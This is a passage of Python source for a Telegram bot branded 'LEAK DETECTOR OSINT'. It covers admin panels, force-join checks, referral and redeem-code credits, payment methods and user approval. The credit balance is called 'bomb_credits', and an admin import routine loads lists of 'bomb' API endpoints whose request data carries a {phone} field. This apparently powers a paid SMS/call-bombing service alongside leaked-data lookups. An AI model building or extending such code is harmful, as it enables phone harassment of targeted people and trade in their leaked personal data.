    elif data.startswith("setwordspecbtn:"):
        btn = data.split(":",1)[1]; context.user_data["setword_spec_target"] = btn; context.user_data["admin_action"] = "setword_spec_value"
        await q.edit_message_text(f"🎯 `{btn}` – Send value:", reply_markup=get_back_keyboard())
    elif data.startswith("protectbtn:"):
        btn = data.split(":",1)[1]; context.user_data["protect_target"] = btn; context.user_data["admin_action"] = "protect_value"
        await q.edit_message_text(f"🛡️ Value for `{btn}`:", reply_markup=get_back_keyboard())
    elif data.startswith("grouponlybtn:"):
        btn = data.split(":",1)[1]; pb = load_per_button()
        cur = pb.get("group_only", {}).get(btn, False); set_group_only(btn, not cur)
        await q.edit_message_text(f"👥 `{btn}`: **{'✅ ON' if not cur else '🚫 OFF'}**", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data.startswith("jsonadd:"):
        btn = data.split(":",1)[1]; context.user_data["json_add_target"] = btn; context.user_data["admin_action"] = "json_add_key"
        await q.edit_message_text(f"📝 Key for `{btn}`:", reply_markup=get_back_keyboard())
    elif data.startswith("replapi:"):
        btn = data.split(":",1)[1]
        if btn == "__global__":
            await q.answer("❌ GLOBAL API replace is not supported. Pick a specific button.", show_alert=True)
            return
        context.user_data["replace_api_target"] = btn; context.user_data["admin_action"] = "replace_api_value"
        cur = get_api_url(btn)
        disp = LOOKUP_TO_DISPLAY.get(btn, btn)
        await q.edit_message_text(
            f"🔄 <b>Replace API — {html.escape(disp)}</b> (<code>{html.escape(btn)}</code>)\n\n"
            f"<b>Current:</b>\n<code>{html.escape(cur or 'Not set')}</code>\n\n"
            f"📝 Send the new API URL (ending with <code>=</code> or using a placeholder like <code>{{query}}</code> / <code>{{}}</code>):",
            parse_mode="HTML",
            reply_markup=get_back_keyboard()
        )
    elif data.startswith("undoapi:"):
        btn = data.split(":",1)[1]
        if undo_api_override(btn): await q.edit_message_text(f"↩️ Restored `{btn}`.", reply_markup=get_back_keyboard())
        else: await q.edit_message_text("❌ No backup.", reply_markup=get_back_keyboard())
    elif data.startswith("setprompt:"):
        btn = data.split(":",1)[1]; context.user_data["set_prompt_target"] = btn; context.user_data["admin_action"] = "set_prompt_value"
        cur = get_button_prompt(btn)
        await q.edit_message_text(f"✏️ **`{btn}`**\n\nCurrent:\n{cur[:200]}\n\nSend new:", reply_markup=get_back_keyboard())
    elif data.startswith("delbtn_"):
        n = data[7:]; cb = load_custom_buttons(); cb.pop(n, None); save_custom_buttons(cb); invalidate_menu_cache()
        await q.edit_message_text("🗑️ Removed.", reply_markup=get_back_keyboard())
    elif data.startswith("delfj_"):
        try:
            i = int(data[6:]); js = load_force_joins()
            if 0 <= i < len(js): js.pop(i); save_force_joins(js)
            await q.edit_message_text("🗑️ Removed.", reply_markup=get_back_keyboard())
        except: pass
    elif data.startswith("delaw:"): remove_add_word(data[6:]); await q.edit_message_text("🗑️ Removed.", reply_markup=get_back_keyboard())
    elif data.startswith("delsw:"): remove_set_word(data[6:]); await q.edit_message_text("🗑️ Removed.", reply_markup=get_back_keyboard())
    elif data.startswith("delssw:"):
        p = data[7:]
        if "|" in p: btn, v = p.split("|",1); remove_specific_set_word(btn, v)
        await q.edit_message_text("🗑️ Removed.", reply_markup=get_back_keyboard())
    elif data.startswith("delprot:"):
        p = data[8:]
        if "|" in p: btn, v = p.split("|",1); unprotect_value(btn, v)
        await q.edit_message_text("🔓 Unprotected.", reply_markup=get_back_keyboard())
    elif data.startswith("deljson:"):
        p = data[8:]
        if "|" in p: btn, k = p.split("|",1); remove_json_add(btn, k)
        await q.edit_message_text("🗑️ Removed.", reply_markup=get_back_keyboard())
    elif data == "admin_back":
        clear_user_pending_actions(context)
        try:
            await q.edit_message_text(get_admin_panel_header(), parse_mode="Markdown", reply_markup=get_cached_menu())
        except Exception:
            await q.edit_message_text("🛠️ Admin Panel", reply_markup=get_cached_menu())

# ==================== VERIFY ====================
async def _notify_admins_fj_error(context, errors):
    now_ts = time.time()
    last_ts = context.bot_data.get("_last_fj_err_notify", 0)
    if now_ts - last_ts < 120:
        return
    context.bot_data["_last_fj_err_notify"] = now_ts
    all_joins = load_force_joins()
    lines = ["⚠️ <b>FORCE JOIN CHECK ERROR</b>", "━━━━━━━━━━━━━━━━━━━━"]
    del_kb = []
    for ch, err_msg in errors[:5]:
        nm = str(ch.get('name', 'Channel'))
        cid = str(ch.get('chat_id'))
        lines.append(
            f"• <b>{html.escape(nm)}</b> (<code>{html.escape(cid)}</code>)\n"
            f"  <i>{html.escape(str(err_msg)[:150])}</i>"
        )
        for idx, ex in enumerate(all_joins):
            if str(ex.get("chat_id")) == cid:
                del_kb.append([InlineKeyboardButton(f"🗑️ Remove {nm[:20]}", callback_data=f"delfj_{idx}")])
                break
    lines.append("\n💡 <i>Fix: Bot ko channel/group me <b>Admin</b> banayein ya neeche se galat entry remove karein.</i>")
    txt = "\n".join(lines)
    rm = InlineKeyboardMarkup(del_kb) if del_kb else None
    for aid in set(ADMIN_IDS) | load_extra_admins():
        try:
            await context.bot.send_message(chat_id=aid, text=txt, parse_mode="HTML", reply_markup=rm)
        except Exception:
            pass

async def verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; uid = q.from_user.id; user = q.from_user
    ok, missing, errors = await check_force_join_detailed(uid, context)
    if ok:
        await q.answer("✅ Verified!", show_alert=True)
        pending_ref = context.user_data.pop("pending_ref", None)
        users_before = load_all_users()
        data_before = load_data()
        is_new_user = (str(uid) not in users_before) and (str(uid) not in data_before)
        if is_new_user and pending_ref and int(pending_ref) != uid:
            await _award_referral_bonus(context, int(pending_ref), user)
        track_user(user)
        ud_all = load_data()
        ud = get_user_data(uid, user.first_name)
        ud["username"] = user.username or "NoUsername"
        ud_all[str(uid)] = ud
        save_data(ud_all)
        try:
            await q.edit_message_text("✅ <b>Verified!</b> You have joined the required channel.", parse_mode="HTML")
        except Exception:
            pass
        credits = get_credits(uid)
        safe_fname = html.escape(user.full_name or "User")
        welcome_txt = (
            f"╭───────────────────────╮\n"
            f"│ 🔍 <b>LEAK DETECTOR OSINT</b>\n"
            f"╰───────────────────────╯\n"
            f"👤 <b>Welcome, {safe_fname}!</b>\n\n"
            f"<blockquote>💰 <b>Available Credits:</b> <code>{credits}</code>\n"
            f"⚡ <b>Billing:</b> 1 credit per successful search\n"
            f"🛡️ <b>Failed / empty searches are FREE</b></blockquote>\n\n"
            f"👇 <i>Select any module below to start:</i>"
        )
        try:
            await context.bot.send_message(chat_id=q.message.chat_id, text=welcome_txt, parse_mode="HTML", reply_markup=get_keyboard(uid))
        except Exception:
            await context.bot.send_message(chat_id=q.message.chat_id, text="👋 Welcome! Select any module below:", reply_markup=get_keyboard(uid))
        return
    if missing:
        names = ", ".join(str(ch.get("name", "Channel")) for ch in missing[:4])
        await q.answer(
            f"❌ Join first: {names}\n"
            f"Make sure you joined with THIS account (ID: {uid}) and approved if private request.",
            show_alert=True,
        )
        try:
            await q.edit_message_reply_markup(reply_markup=force_join_keyboard(missing))
        except Exception:
            pass
        return
    # User appears to have joined valid channels, but Telegram returned an API error
    await q.answer("⚠️ Could not verify right now. Admin has been notified to make the bot Admin in the channel.", show_alert=True)
    if errors:
        await _notify_admins_fj_error(context, errors)

async def _award_referral_bonus(context, referrer_id, new_user):
    try:
        ref_credits = get_referral_credits()
        rd = load_data()
        rid = str(referrer_id)
        if rid not in rd:
            rd[rid] = {"name": "Unknown", "bomb_credits": get_default_credits(), "username": None, "signup_credits_given": True, "signup_at": now_ist().isoformat()}
        rd[rid]["bomb_credits"] = rd[rid].get("bomb_credits", 0) + ref_credits
        rd[rid]["referral_count"] = rd[rid].get("referral_count", 0) + 1
        save_data(rd)
        refs = load_referrals()
        refs.setdefault(rid, []).append({
            "user_id": new_user.id,
            "name": new_user.full_name,
            "username": new_user.username or "N/A",
            "at": now_ist().isoformat()
        })
        save_referrals(refs)
        try:
            await context.bot.send_message(
                chat_id=referrer_id,
                text=(f"🎉 *NEW REFERRAL!*\n━━━━━━━━━━━━━━━━━━━━\n"
                      f"👤 *{new_user.full_name}* just joined via your link!\n"
                      f"🆔 `{new_user.id}`\n🌐 @{new_user.username or 'N/A'}\n\n"
                      f"💳 *+{ref_credits} credits added to your account!*"),
                parse_mode="Markdown"
            )
        except Exception:
            pass
    except Exception as e:
        logger.error(f"Referral credit error: {e}")

# ==================== START ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user; uid = user.id
    # Preserve referral argument before clearing pending actions
    incoming_ref = None
    if context.args and str(context.args[0]).startswith("ref_"):
        ref_str = str(context.args[0])[4:]
        if ref_str.isdigit() and int(ref_str) != uid:
            incoming_ref = int(ref_str)
    prev_pending_ref = context.user_data.get("pending_ref")
    context.user_data["__uid"] = uid
    clear_user_pending_actions(context)
    pending_ref = incoming_ref if incoming_ref is not None else prev_pending_ref

    track_group(update.effective_chat)

    mt = load_maintenance()
    if mt.get("enabled") and not is_admin(uid):
        await reply_message(update, context, mt.get("message", "🛠️ Maintenance."), include_user_tag=False); return
    if uid in load_blocked():
        br = load_ban_reason().get(str(uid), "")
        msg = "⛔ **Blocked.**"
        if br: msg += f"\n\n📌 Reason: _{br}_"
        await reply_message(update, context, msg); return

    # Enforce Force Join FIRST — before awarding referral/signup credits
    if not await enforce_force_join_message(update, context, heading="Join Required to Start!"):
        if pending_ref is not None:
            context.user_data["pending_ref"] = pending_ref
        return

    context.user_data.pop("pending_ref", None)
    users_before = load_all_users()
    data_before = load_data()
    is_new_user = (str(uid) not in users_before) and (str(uid) not in data_before)

    if is_new_user and pending_ref is not None and int(pending_ref) != uid:
        await _award_referral_bonus(context, int(pending_ref), user)

    track_user(user)
    ud_all = load_data()
    ud = get_user_data(uid, user.first_name)
    ud["username"] = user.username or "NoUsername"
    ud_all[str(uid)] = ud
    save_data(ud_all)

    if is_admin(uid):
        await reply_message(update, context,
            "👑 **ADMIN ACCESS**\n━━━━━━━━━━━━━━━━━━━━━━\n\n🎯 **Welcome back, Commander!**\n\n"
            "**Actions:**\n• 🎛️ Manage buttons & APIs\n• 👥 Approve/Block users\n• 🎫 Grant credits\n"
            "• 💰 Manage payments\n• ⭐ Premium system\n• 🔗 Referral settings\n• 🎟️ Redeem codes\n• 🎨 Branding\n• 📊 Analytics\n\n🛠️ Select option below:",
            reply_markup=get_keyboard(uid)); return

    gm = load_global_mode()
    is_approved = is_user_approved(uid) or get_credits(uid) > 0 or gm.get("everyone_approved", False)
    if not is_approved:
        p = load_pending(); is_first = uid not in p
        if uid not in p: p.add(uid); save_pending(p)
        add_premium_pending(uid, user.username, user.full_name)
        if is_first:
            try:
                notify_txt = (f"🔔 **NEW USER STARTED BOT**\n━━━━━━━━━━━━━━━━━━━━━━\n"
                              f"👤 **Name:** {user.full_name}\n🆔 `{uid}`\n🌐 @{user.username or 'N/A'}\n"
                              f"🕐 {now_ist().strftime('%d-%m-%Y %I:%M:%S %p IST')}\n\n⭐ Added to Premium Pending.")
                kb_notify = InlineKeyboardMarkup([[InlineKeyboardButton("⭐ View Premium Pending", callback_data="admin_premium_pending")]])
                for aid in ADMIN_IDS + list(load_extra_admins()):
                    try: await context.bot.send_message(chat_id=aid, text=notify_txt, parse_mode="Markdown", reply_markup=kb_notify)
                    except: pass
            except: pass

    w = load_welcome()
    if w.get("enabled") and w.get("message") and is_approved:
        await reply_message(update, context, w["message"], reply_markup=get_keyboard(uid)); return

    a_info = load_approvals().get(str(uid), {})
    exp_txt = ""
    if a_info.get("expires"): exp_txt = f"\n⏰ **Expires:** `{to_ist_str(a_info['expires'])}`"
    elif a_info.get("duration_days", 0) == 0 and a_info.get("approved"): exp_txt = "\n⏰ **Duration:** ♾️ Permanent"
    credits = get_credits(uid)
    features = build_features_list()

    safe_fname = html.escape(user.full_name or "User")
    msg = (
        f"╭───────────────────────╮\n"
        f"│ 🔍 <b>LEAK DETECTOR OSINT</b>\n"
        f"╰───────────────────────╯\n"
        f"👤 <b>Welcome, {safe_fname}!</b>{exp_txt.replace('**', '').replace('`', '')}\n\n"
        f"<blockquote>💰 <b>Available Credits:</b> <code>{credits}</code>\n"
        f"⚡ <b>Billing:</b> 1 credit per successful search\n"
        f"🛡️ <b>Failed / empty searches are FREE</b></blockquote>\n\n"
        f"📋 <b>AVAILABLE MODULES</b>\n"
        f"{html.escape(features)}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👇 <i>Select a module below to start:</i>"
    )

    await safe_reply_html(update, msg, reply_markup=get_keyboard(uid))

# ==================== HANDLE PHOTO ====================
async def handle_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_admin(user.id): return
    if context.user_data.get("admin_action") != "pay_add_qr": return
    msg = update.message
    if not msg.photo: return
    try:
        file_id = msg.photo[-1].file_id
        pay = load_payment()
        pay["qr_image_file_id"] = file_id
        pay_name = context.user_data.pop("pay_new_name", None)
        pay_value = context.user_data.pop("pay_new_value", "")
        pay_emoji = context.user_data.pop("pay_new_emoji", "💰")
        pay_note = context.user_data.pop("pay_new_note", "")
        if pay_name:
            pay.setdefault("methods", []).append({"name": pay_name, "value": pay_value, "emoji": pay_emoji, "note": pay_note})
        pay["enabled"] = True
        save_payment(pay)
        context.user_data.pop("admin_action", None); invalidate_menu_cache()
        if pay_name:
            await msg.reply_photo(photo=file_id, caption=f"✅ **METHOD & QR SAVED!**\n\n{pay_emoji} **{pay_name}**\n💳 `{pay_value}`", parse_mode="Markdown", reply_markup=get_back_keyboard())
        else:
            await msg.reply_photo(photo=file_id, caption="✅ **QR Image Saved!**", parse_mode="Markdown", reply_markup=get_back_keyboard())
    except Exception as e: await msg.reply_text(f"❌ Error: `{e}`", parse_mode="Markdown")

# ==================== HANDLE DOCUMENT ====================
async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_admin(user.id): return
    if context.user_data.get("admin_action") != "add_bomb_api_text": return
    doc = update.message.document
    if not doc: return
    doc_name = (doc.file_name or "").lower()
    if not doc_name.endswith((".txt", ".csv", ".json", ".log")):
        await update.message.reply_text("❌ Send only `.txt/.csv/.json`", parse_mode="Markdown"); return
    try:
        file = await context.bot.get_file(doc.file_id)
        content = await file.download_as_bytearray(); text = content.decode("utf-8", errors="ignore")
        if doc_name.endswith(".json"):
            try:
                parsed = json.loads(text)
                if isinstance(parsed, list):
                    lines = []
                    for obj in parsed:
                        if isinstance(obj, dict) and "url" in obj:
                            nm = obj.get("name", obj["url"][:40]); mn = obj.get("method", "POST")
                            hd = json.dumps(obj.get("headers", {})); dt = json.dumps(obj.get("data", {"phone": "{phone}"}))
                            lines.append(f"{nm} | {obj['url']} | {mn} | {hd} | {dt}")
                    text = "\n".join(lines)
            except: pass
        result = add_bomb_apis_from_text(text)
        context.user_data.pop("admin_action", None)
        report = (f"✅ **IMPORT COMPLETE**\n✅ Added: `{result['added']}` | ⏭️ Skipped: `{result['skipped']}` | ❌ Invalid: `{result['invalid']}`\n📦 Total: `{len(load_custom_bomb_apis())}`")
        await update.message.reply_text(report, parse_mode="Markdown")
    except Exception as e: await update.message.reply_text(f"❌ Error: `{e}`", parse_mode="Markdown")

# ==================== HANDLE MESSAGE ====================
async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user; uid = user.id
    context.user_data["__uid"] = uid
    chat_type = update.effective_chat.type
    text = update.message.text.strip() if update.message.text else ""
    track_user(user); track_group(update.effective_chat)

    mt = load_maintenance()
    if mt.get("enabled") and not is_admin(uid): await reply_message(update, context, mt.get("message", "🛠️ Maintenance."), include_user_tag=False); return
    if chat_type == "private" and not is_admin(uid):
        dm = load_dm_mode().get("enabled", True); dmp = load_dm_perm()
        if not dm and uid not in dmp: await reply_message(update, context, "🚫 **DM disabled.**", include_user_tag=False); return
    if not await enforce_force_join_message(update, context, heading="Join Required!"):
        return

    if text.lower() in ("/cancel", "cancel"):
        clear_user_pending_actions(context)
        await reply_message(update, context, "🚫 **Action cancelled.**", reply_markup=get_keyboard(uid), include_user_tag=False)
        return

    util_btn = resolve_utility_button(text)

    if is_menu_button(text):
        clear_user_pending_actions(context)

    # Referral accessible without approval
    if util_btn == "refer":
        await show_referral_message(update, context, uid)
        return

    # Redeem Code accessible without approval
    if util_btn == "redeem":
        context.user_data["awaiting_redeem"] = True
        await reply_message(update, context,
            "🎟️ *REDEEM CODE*\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "📝 *Send your redeem code below:*\n\n"
            "💡 _Example:_ `ABC123XY45`\n\n"
            "ℹ️ Code is case-insensitive.\n"
            "✅ Credits are added instantly!",
            include_user_tag=False)
        return

    # Handle redeem code input
    if context.user_data.get("awaiting_redeem"):
        context.user_data.pop("awaiting_redeem", None)
        code = text.strip().upper()
        codes = load_redeem_codes()
        if code not in codes:
            await reply_message(update, context, "❌ **Invalid redeem code.**\n\nPlease check and try again.", include_user_tag=False)
            return
        info = codes[code]
        used_by = info.get("used_by", [])
        max_users = info.get("max_users", 0)
        if uid in used_by:
            await reply_message(update, context, "⚠️ **You already used this code!**\n\nEach code can be used only once per user.", include_user_tag=False)
            return
        if len(used_by) >= max_users:
            await reply_message(update, context, "🔴 **This code has reached its maximum usage limit.**\n\nTry another code.", include_user_tag=False)
            return
        credits_amt = info.get("credits", 0)
        data = load_data(); uid_str = str(uid)
        if uid_str not in data:
            data[uid_str] = {"name": user.full_name, "bomb_credits": 0, "username": user.username or "N/A"}
        data[uid_str]["bomb_credits"] = data[uid_str].get("bomb_credits", 0) + credits_amt
        data[uid_str]["username"] = user.username or "N/A"
        save_data(data)
        used_by.append(uid)
        info["used_by"] = used_by
        codes[code] = info
        save_redeem_codes(codes)
        remaining_uses = max_users - len(used_by)
        new_balance = data[uid_str]["bomb_credits"]
        await reply_message(update, context,
            f"🎉 **REDEEM SUCCESSFUL!**\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🎟️ **Code:** `{code}`\n"
            f"💰 **Added:** `+{credits_amt}` credits\n"
            f"🔥 **New Balance:** `{new_balance}` credits 🔥\n\n"
            f"📊 **Code Uses Left:** `{remaining_uses}/{max_users}`\n\n"
            f"✅ _Start using the bot now!_",
            include_user_tag=False)
        log_query(uid, user.first_name, "redeem", code)
        return

    def access():
        if is_admin(uid): return True, None, True
        if uid in load_blocked(): return False, "⛔ Blocked.", False
        gm = load_global_mode()
        if gm.get("everyone_approved", False): return True, None, True
        if is_user_approved(uid): return True, None, True
        d = get_user_data(uid); c = d.get("bomb_credits", 0)
        if c > 0: return True, d, False
        return False, "⛔ **Access Denied**", False

    ok, ud, perm = access()

    if not ok and not is_admin(uid):
        await show_approval_required(update); return

    if is_admin(uid) and context.user_data.get("admin_action"):
        a = context.user_data.get("admin_action")
        if a == "pay_add_name":
            context.user_data["pay_new_name"] = text; context.user_data["admin_action"] = "pay_add_value"
            await reply_message(update, context, f"💰 **2/5** – Name: `{text}`\n\nSend **value**:"); return
        elif a == "pay_add_value":
            context.user_data["pay_new_value"] = text; context.user_data["admin_action"] = "pay_add_emoji"
            await reply_message(update, context, f"💰 **3/5** – Send **emoji** (or `skip`):"); return
        elif a == "pay_add_emoji":
            emoji = "💰" if text.lower() == "skip" else text; context.user_data["pay_new_emoji"] = emoji
            context.user_data["admin_action"] = "pay_add_note"
            await reply_message(update, context, f"💰 **4/5** – Send **note** (or `skip`):"); return
        elif a == "pay_add_note":
            note = "" if text.lower() == "skip" else text; context.user_data["pay_new_note"] = note
            context.user_data["admin_action"] = "pay_add_qr"
            await reply_message(update, context, f"💰 **5/5** – Send **QR image** _(as photo)_ OR `skip`:"); return
        elif a == "pay_add_qr":
            if text.lower() == "skip":
                context.user_data.pop("admin_action", None)
                name = context.user_data.pop("pay_new_name", "?"); value = context.user_data.pop("pay_new_value", "")
                emoji = context.user_data.pop("pay_new_emoji", "💰"); note = context.user_data.pop("pay_new_note", "")
                pay = load_payment(); pay.setdefault("methods", []).append({"name": name, "value": value, "emoji": emoji, "note": note}); pay["enabled"] = True; save_payment(pay); invalidate_menu_cache()
                await reply_message(update, context, f"✅ **METHOD ADDED**\n\n{emoji} **{name}**\n💳 `{value}`"); return
            else: await reply_message(update, context, "📸 Send **photo** or `skip`:"); return
        elif a == "plan_add_label":
            context.user_data["plan_label"] = text; context.user_data["admin_action"] = "plan_add_price"
            await reply_message(update, context, f"💎 **2/3** – Send **price**:"); return
        elif a == "plan_add_price":
            if not text.isdigit(): await reply_message(update, context, "❌ Numeric only."); return
            context.user_data["plan_price"] = text; context.user_data["admin_action"] = "plan_add_note"
            await reply_message(update, context, f"💎 **3/3** – Send **note** (or `skip`):"); return
        elif a == "plan_add_note":
            note = "" if text.lower() == "skip" else text
            label = context.user_data.pop("plan_label", "?"); price = context.user_data.pop("plan_price", "0"); context.user_data.pop("admin_action", None)
            pay = load_payment(); pay.setdefault("premium_plans", []).append({"label": label, "price": price, "note": note}); pay["enabled"] = True; save_payment(pay); invalidate_menu_cache()
            await reply_message(update, context, f"✅ **PLAN ADDED**\n📅 {label} – ₹`{price}`"); return
        elif a == "pay_set_text":
            context.user_data.pop("admin_action", None); pay = load_payment(); pay["text"] = text; save_payment(pay)
            await reply_message(update, context, f"✅ Updated:\n\n`{text}`"); return
        elif a == "set_default_credits":
            context.user_data.pop("admin_action", None)
            if not text.isdigit(): await reply_message(update, context, "❌ Send number."); return
            cfg = load_config(); cfg["default_credits"] = int(text); save_config(cfg); invalidate_menu_cache()
            await reply_message(update, context, f"✅ **Default signup credits set to `{text}`**"); return
        elif a == "set_referral_credits":
            context.user_data.pop("admin_action", None)
            if not text.isdigit(): await reply_message(update, context, "❌ Send number."); return
            cfg = load_config(); cfg["referral_credits"] = int(text); save_config(cfg); invalidate_menu_cache()
            await reply_message(update, context, f"✅ **Referral credits set to `{text}`**"); return
        # REDEEM CODE ADMIN FLOW
        elif a == "redeem_credits":
            if not text.isdigit() or int(text) <= 0:
                await reply_message(update, context, "❌ Send a positive number."); return
            context.user_data["redeem_credits"] = int(text)
            context.user_data["admin_action"] = "redeem_max_users"
            await reply_message(update, context,
                f"🎁 **CREATE REDEEM CODE** — Step 2/2\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"💰 Credits: `{text}`\n\n"
                f"👥 **Max how many users can use this code?**\n\n"
                f"📝 Send a number (e.g. `1`, `5`, `10`, `100`):")
            return
        elif a == "redeem_max_users":
            if not text.isdigit() or int(text) <= 0:
                await reply_message(update, context, "❌ Send a positive number."); return
            credits = context.user_data.pop("redeem_credits", 0)
            max_users = int(text)
            code = generate_redeem_code(10)
            codes = load_redeem_codes()
            codes[code] = {
                "credits": credits,
                "max_users": max_users,
                "used_by": [],
                "created_at": now_ist().isoformat(),
                "created_by": uid
            }
            save_redeem_codes(codes)
            context.user_data.pop("admin_action", None)
            txt, kb = _build_redeem_menu_view()
            await reply_message(update, context,
                f"✅ **CODE CREATED:** `{code}`\n\n" + txt,
                reply_markup=kb)
            return
        elif a == "edit_poweredby":
            context.user_data.pop("admin_action", None)
            cfg = load_config()
            if text.lower() == "default":
                cfg["powered_by"] = "✨ *Powered by @{owner}*"
            else:
                cfg["powered_by"] = text
            cfg["powered_by_enabled"] = True
            save_config(cfg); invalidate_menu_cache()
            preview = powered_by_text(prefix="")
            await reply_message(update, context, f"✅ **Powered-By updated!**\n\nPreview:\n{preview}"); return
        elif a == "set_owner_username":
            context.user_data.pop("admin_action", None)
            uname = text.strip().lstrip("@")
            if not uname or " " in uname or len(uname) < 4: await reply_message(update, context, "❌ Invalid."); return
            cfg = load_config()
            cfg["owner_username"] = uname
            cfg["owner_display"] = f"@{uname}"
            save_config(cfg); invalidate_menu_cache()
            await reply_message(update, context, f"✅ **OWNER UPDATED**\n👤 `@{uname}`\n🔗 `https://t.me/{uname}`"); return
        elif a == "credit_all_amount":
            context.user_data.pop("admin_action", None)
            if not text.isdigit(): await reply_message(update, context, "❌ Send number."); return
            amt = int(text); cnt = add_credits_all(amt)
            await reply_message(update, context, f"✅ **CREDIT ALL**\n👥 Users: `{cnt}`\n💳 Each: `{amt}`"); return
        elif a == "approve_with_duration":
            context.user_data.pop("admin_action", None)
            days = context.user_data.pop("approve_duration", 30); ids = re.findall(r'\d+', text)
            if not ids: await reply_message(update, context, "❌ No IDs found. Action cancelled."); return
            label = "♾️ Permanent" if days == 0 else f"{days} days"
            for tid in ids:
                t = int(tid); set_approval(t, days)
                try: await context.bot.send_message(chat_id=t, text=f"🎉 **ACCESS GRANTED!**\n⏰ **{label}**", parse_mode="Markdown", reply_markup=get_keyboard(t))
                except: pass
            await reply_message(update, context, f"✅ **APPROVED** `{len(ids)}` for {label}"); return
        elif a == "add_bomb_api_text":
            context.user_data.pop("admin_action", None); result = add_bomb_apis_from_text(text)
            await reply_message(update, context, f"✅ Added: `{result['added']}` | ⏭️ Skipped: `{result['skipped']}` | ❌ Invalid: `{result['invalid']}`"); return
        elif a == "broadcast":
            context.user_data.pop("admin_action", None); data = load_data(); cnt = 0
            for u in data:
                try: await context.bot.send_message(chat_id=int(u), text=f"📢 {text}"); cnt += 1
                except: pass
            await reply_message(update, context, f"✅ Sent `{cnt}`."); return
        elif a == "find_user":
            context.user_data.pop("admin_action", None); uname = text.lstrip("@").lower(); users = load_all_users(); found = []
            for us, info in users.items():
                if info.get("username","").lower() == uname: found.append((us, info))
            if not found: await reply_message(update, context, "❌ No user."); return
            txt = f"🔎 **Found {len(found)}:**\n\n"
            for us, info in found: txt += f"• `{us}` – {info.get('full_name','?')}\n  @{info.get('username')}\n  Credits: `{get_credits(int(us))}`\n\n"
            await reply_message(update, context, txt); return
        elif a == "approve_user":
            context.user_data.pop("admin_action", None); ids = re.findall(r'\d+', text)
            if not ids: await reply_message(update, context, "❌ No IDs found. Action cancelled."); return
            lst = []
            for tid in ids:
                t = int(tid); set_approval(t, 0); lst.append(str(t))
                try: await context.bot.send_message(chat_id=t, text="🎉 *Your account has been Approved!*", parse_mode="Markdown")
                except: pass
            await reply_message(update, context, f"✅ **Bulk Approved** `{len(lst)}`"); return
        elif a == "unapprove_user":
            context.user_data.pop("admin_action", None); ids = re.findall(r'\d+', text)
            for tid in ids: remove_approval(int(tid))
            await reply_message(update, context, f"❌ Unapproved `{len(ids)}`."); return
        elif a == "block_id":
            context.user_data["block_targets"] = re.findall(r'\d+', text); context.user_data["admin_action"] = "block_reason"
            await reply_message(update, context, "🎫 Send reason (or `-`):"); return
        elif a == "block_reason":
            ids = context.user_data.pop("block_targets", []); context.user_data.pop("admin_action", None)
            b = load_blocked(); br = load_ban_reason()
            for tid in ids:
                t = int(tid); b.add(t)
                if text and text != "-": br[str(t)] = text
                try: await context.bot.send_message(chat_id=t, text="⛔ Blocked.")
                except: pass
            save_blocked(b); save_ban_reason(br)
            await reply_message(update, context, f"🚫 Blocked `{len(ids)}`."); return
        elif a == "view_notes" and text.isdigit():
            context.user_data["notes_target"] = int(text); context.user_data["admin_action"] = "add_note"
            t = int(text); notes = load_user_notes().get(str(t), [])
            txt = f"📝 **Notes for `{t}`:**\n\n" + ("\n".join([f"{i}. {n}" for i, n in enumerate(notes, 1)]) if notes else "None") + "\n\nSend new (or `clear`):"
            await reply_message(update, context, txt); return
        elif a == "add_note":
            t = context.user_data.pop("notes_target", None); context.user_data.pop("admin_action", None)
            if not t: return
            notes = load_user_notes()
            if text.lower() == "clear": notes.pop(str(t), None); save_user_notes(notes); await reply_message(update, context, "🗑️ Cleared."); return
            notes.setdefault(str(t), []).append(f"[{now_ist().strftime('%Y-%m-%d %H:%M')} IST] {text}")
            save_user_notes(notes); await reply_message(update, context, "📝 Added."); return
        elif a == "set_welcome":
            context.user_data.pop("admin_action", None); w = load_welcome()
            if text.lower() == "off": w["enabled"] = False; save_welcome(w); await reply_message(update, context, "👋 Disabled."); return
            w["message"] = text; w["enabled"] = True; save_welcome(w)
            await reply_message(update, context, f"👋 Set:\n\n`{text}`"); return
        elif a == "unblock":
            context.user_data.pop("admin_action", None); ids = re.findall(r'\d+', text)
            b = load_blocked(); br = load_ban_reason()
            for tid in ids: b.discard(int(tid)); br.pop(str(int(tid)), None)
            save_blocked(b); save_ban_reason(br)
            await reply_message(update, context, f"✅ Unblocked `{len(ids)}`."); return
        elif a == "addcredits":
            if not context.user_data.get("credit_targets"):
                tokens = text.strip().split()
                if len(tokens) == 2 and tokens[0].isdigit() and tokens[1].isdigit():
                    tid = int(tokens[0]); amt = int(tokens[1])
                    context.user_data.pop("admin_action", None)
                    add_credits(tid, amt)
                    try: await context.bot.send_message(chat_id=tid, text=f"🎉 +{amt} credits! Balance: `{get_credits(tid)}`", parse_mode="Markdown")
                    except: pass
                    await reply_message(update, context, f"✅ Added `{amt}` credits to `{tid}`. Balance: `{get_credits(tid)}`")
                    return
                ids = re.findall(r'\d+', text)
                if not ids:
                    context.user_data.pop("admin_action", None)
                    await reply_message(update, context, "❌ No IDs found. Action cancelled.")
                    return
                context.user_data["credit_targets"] = ids
                await reply_message(update, context, f"🎫 Send amount:")
            else:
                context.user_data.pop("admin_action", None)
                ids = context.user_data.pop("credit_targets", [])
                if text.isdigit():
                    amt = int(text)
                    for tid in ids:
                        t = int(tid); add_credits(t, amt)
                        try: await context.bot.send_message(chat_id=t, text=f"🎉 +{amt} credits! Balance: `{get_credits(t)}`", parse_mode="Markdown")
                        except: pass
                    await reply_message(update, context, f"✅ Added `{amt}` to `{len(ids)}` user(s).")
                else:
                    await reply_message(update, context, "❌ Invalid amount. Action cancelled.")
            return
        elif a == "removecredits_id":
            if not context.user_data.get("credit_remove_targets"):
                tokens = text.strip().split()
                if len(tokens) == 2 and tokens[0].isdigit():
                    tid = int(tokens[0]); arg2 = tokens[1].lower()
                    context.user_data.pop("admin_action", None)
